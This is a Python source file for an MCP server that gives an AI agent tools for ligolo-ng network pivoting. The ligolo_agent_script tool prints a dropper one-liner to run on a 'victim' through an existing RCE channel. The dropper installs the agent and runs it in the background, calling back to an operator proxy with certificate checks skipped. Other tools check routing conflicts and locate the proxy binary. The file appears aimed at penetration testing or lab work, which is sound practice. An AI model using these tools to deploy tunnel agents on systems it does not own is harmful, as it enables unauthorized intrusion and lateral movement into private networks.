"""MCP server for pyligolo + ligolo-ng operations.

Tools:
    ligolo_agent_script  — print the agent dropper (pip install pyligolo + run)
    ligolo_preflight     — refuse to proceed if tailscale will fight the pivot
    ligolo_route_sanity  — verify routes after the proxy tun comes up
    ligolo_detect_proxy  — locate the ligolo-proxy binary on the operator
    ligolo_connect_test  — run pyligolo locally against a proxy for smoke tests

The *proxy* is still the stock Go binary — this MCP wraps the operator-side
glue (agent delivery + tailscale-safe preflight), not the TUI itself.
"""
from __future__ import annotations

import ipaddress
import json
import os
import shutil
import subprocess
from pathlib import Path

from mcp.server.fastmcp import FastMCP

mcp = FastMCP("pyligolo")


def _tun0_ip() -> str | None:
    try:
        r = subprocess.run(
            ["ip", "-4", "-o", "addr", "show", "tun0"],
            capture_output=True, text=True, timeout=5,
        )
        for tok in r.stdout.split():
            if "/" in tok and tok.split("/")[0].count(".") == 3:
                return tok.split("/")[0]
    except Exception:  # noqa: BLE001
        pass
    return None


def _tailscale_peers() -> list[dict]:
    """Return list of {hostname, allowed_ips: [...]} for tailscale peers (or [])."""
    if not shutil.which("tailscale"):
        return []
    try:
        r = subprocess.run(
            ["tailscale", "status", "--json"],
            capture_output=True, text=True, timeout=5,
        )
        data = json.loads(r.stdout)
    except Exception:  # noqa: BLE001
        return []
    peers = []
    for p in (data.get("Peer") or {}).values():
        peers.append({
            "hostname": p.get("HostName", "?"),
            "allowed_ips": p.get("AllowedIPs") or p.get("PrimaryRoutes") or [],
        })
    return peers


def _tailscale_up() -> bool:
    if not shutil.which("tailscale"):
        return False
    try:
        r = subprocess.run(["tailscale", "status"], capture_output=True, text=True, timeout=3)
        return "Tailscale is stopped" not in (r.stdout + r.stderr)
    except Exception:  # noqa: BLE001
        return False


@mcp.tool()
def ligolo_agent_script(proxy_endpoint: str, ignore_cert: bool = True,
                        retry: bool = True, reconnect: bool = True) -> str:
    """Return a one-liner to deploy the pyligolo agent on a victim.

    `proxy_endpoint` is your proxy's reachable address, e.g. ``10.10.14.5:11601``.
    Run the printed command on the victim via your RCE channel. Requires python3
    with pip; for no-pip targets, clone the repo and run ``python3 -m pyligolo``."""
    flags = [f"--connect {proxy_endpoint}"]
    if ignore_cert:
        flags.append("--ignore-cert")
    if retry:
        flags.append("--retry")
    if not reconnect:
        flags.append("--no-reconnect")
    flagline = " ".join(flags)
    return (
        "# install + run (needs pip)\n"
        "pip install --user pyligolo >/dev/null 2>&1 && "
        f"python3 -m pyligolo {flagline} &\n"
        "\n"
        "# or from the repo (no pip):\n"
        "# git clone https://github.com/Ch0mpaa/pyligolo /tmp/pyl && "
        f"PYTHONPATH=/tmp/pyl python3 -m pyligolo {flagline} &"
    )


@mcp.tool()
def ligolo_preflight(pivot_subnet: str) -> str:
    """Pre-flight BEFORE starting the ligolo-proxy tun. Refuses silently-dangerous
    tailscale conflicts: any peer `AllowedIPs` that overlaps the planned pivot
    subnet means ligolo's tun will fight ``tailscale0`` for the same route.
    `pivot_subnet` = the internal subnet you plan to route (e.g. ``172.16.248.0/24``)."""
    try:
        want = ipaddress.ip_network(pivot_subnet, strict=False)
    except ValueError as exc:
        return f"ERROR: invalid subnet: {exc}"
    lines = [f"planned pivot subnet: {want}"]
    ts_up = _tailscale_up()
    lines.append(f"tailscale up: {ts_up}")
    if not ts_up:
        lines.append("OK — tailscale not up, no routing conflict possible.")
        return "\n".join(lines)
    peers = _tailscale_peers()
    conflicts = []
    for p in peers:
        for aip in p["allowed_ips"]:
            try:
                have = ipaddress.ip_network(aip, strict=False)
            except ValueError:
                continue
            if have.version != want.version:
                continue
            if have.subnet_of(want) or want.subnet_of(have) or have == want:
                conflicts.append(f"  {p['hostname']}: {aip} overlaps {want}")
    if conflicts:
        lines.append("CONFLICT — tailscale peer routes overlap the pivot subnet:")
        lines.extend(conflicts)
        lines.append("Fixes (pick one):")
        lines.append("  1. tailscale set --accept-routes=false   # drop all peer routes")
        lines.append("  2. use a narrower pivot subnet (/28 or /30) that doesn't overlap")
        lines.append("  3. accept the risk and add a specific-prefix low-metric route on the ligolo tun")
        return "\n".join(lines)
    lines.append(f"OK — no tailscale peer routes overlap {want}. Safe to start ligolo tun.")
    return "\n".join(lines)


@mcp.tool()
def ligolo_route_sanity(target_ip: str, expect_iface: str = "ligolo") -> str:
    """Post-flight AFTER the ligolo tun is up. Runs ``ip route get <target>`` and
    PASSES only if the resolved egress iface starts with ``expect_iface`` (default
    ``ligolo``). FAILS loud if it goes via ``tailscale0`` or the default route."""
    try:
        r = subprocess.run(
            ["ip", "route", "get", target_ip],
            capture_output=True, text=True, timeout=3,
        )
    except Exception as exc:  # noqa: BLE001
        return f"ERROR: {type(exc).__name__}: {exc}"
    out = r.stdout.strip() or r.stderr.strip()
    iface = None
    for tok_prev, tok in zip(out.split(), out.split()[1:]):
        if tok_prev == "dev":
            iface = tok
            break
    if iface is None:
        return f"FAIL — could not parse iface from: {out!r}"
    if iface.startswith("tailscale") or iface in ("eth0", "wlan0"):
        return (
            f"FAIL — {target_ip} routes via {iface!r} (NOT {expect_iface}*). "
            f"Route: {out}. Fix: narrow pivot subnet or use a lower route metric."
        )
    if not iface.startswith(expect_iface):
        return f"WARN — {target_ip} routes via {iface!r} (expected {expect_iface}*). Route: {out}"
    return f"OK — {target_ip} routes via {iface}. Full: {out}"


@mcp.tool()
def ligolo_detect_proxy() -> str:
    """Report where the ligolo-proxy Go binary lives (or that it's missing)."""
    candidates = [
        os.path.expanduser("~/tools/ligolo/proxy"),
        "/usr/local/bin/ligolo-proxy",
        "/opt/ligolo/proxy",
        shutil.which("ligolo-proxy") or "",
        shutil.which("proxy") or "",
    ]
    for c in candidates:
        if c and Path(c).is_file() and os.access(c, os.X_OK):
            try:
                r = subprocess.run([c, "-version"], capture_output=True, text=True, timeout=3)
                return f"{c}\n{r.stdout.strip() or r.stderr.strip()}"
            except Exception:  # noqa: BLE001
                return c
    return "ligolo-proxy not found — grab from https://github.com/nicocha30/ligolo-ng/releases"


@mcp.tool()
def ligolo_connect_test(proxy_endpoint: str, ignore_cert: bool = True,
                        timeout_seconds: int = 5) -> str:
    """Local smoke test: start pyligolo against the given proxy for `timeout_seconds`.
    Returns success if the agent survived the TLS + yamux + InfoRequest round-trip
    (proxy log shows ``Agent joined``)."""
    cmd = ["python3", "-m", "pyligolo", "--connect", proxy_endpoint, "--no-reconnect"]
    if ignore_cert:
        cmd.append("--ignore-cert")
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout_seconds)
    except subprocess.TimeoutExpired:
        return f"OK (ran to timeout {timeout_seconds}s with no crash — check proxy for 'Agent joined')"
    tail = (r.stdout + r.stderr).strip().splitlines()[-5:]
    return f"exited rc={r.returncode}, tail:\n" + "\n".join(tail)


if __name__ == "__main__":
    mcp.run()
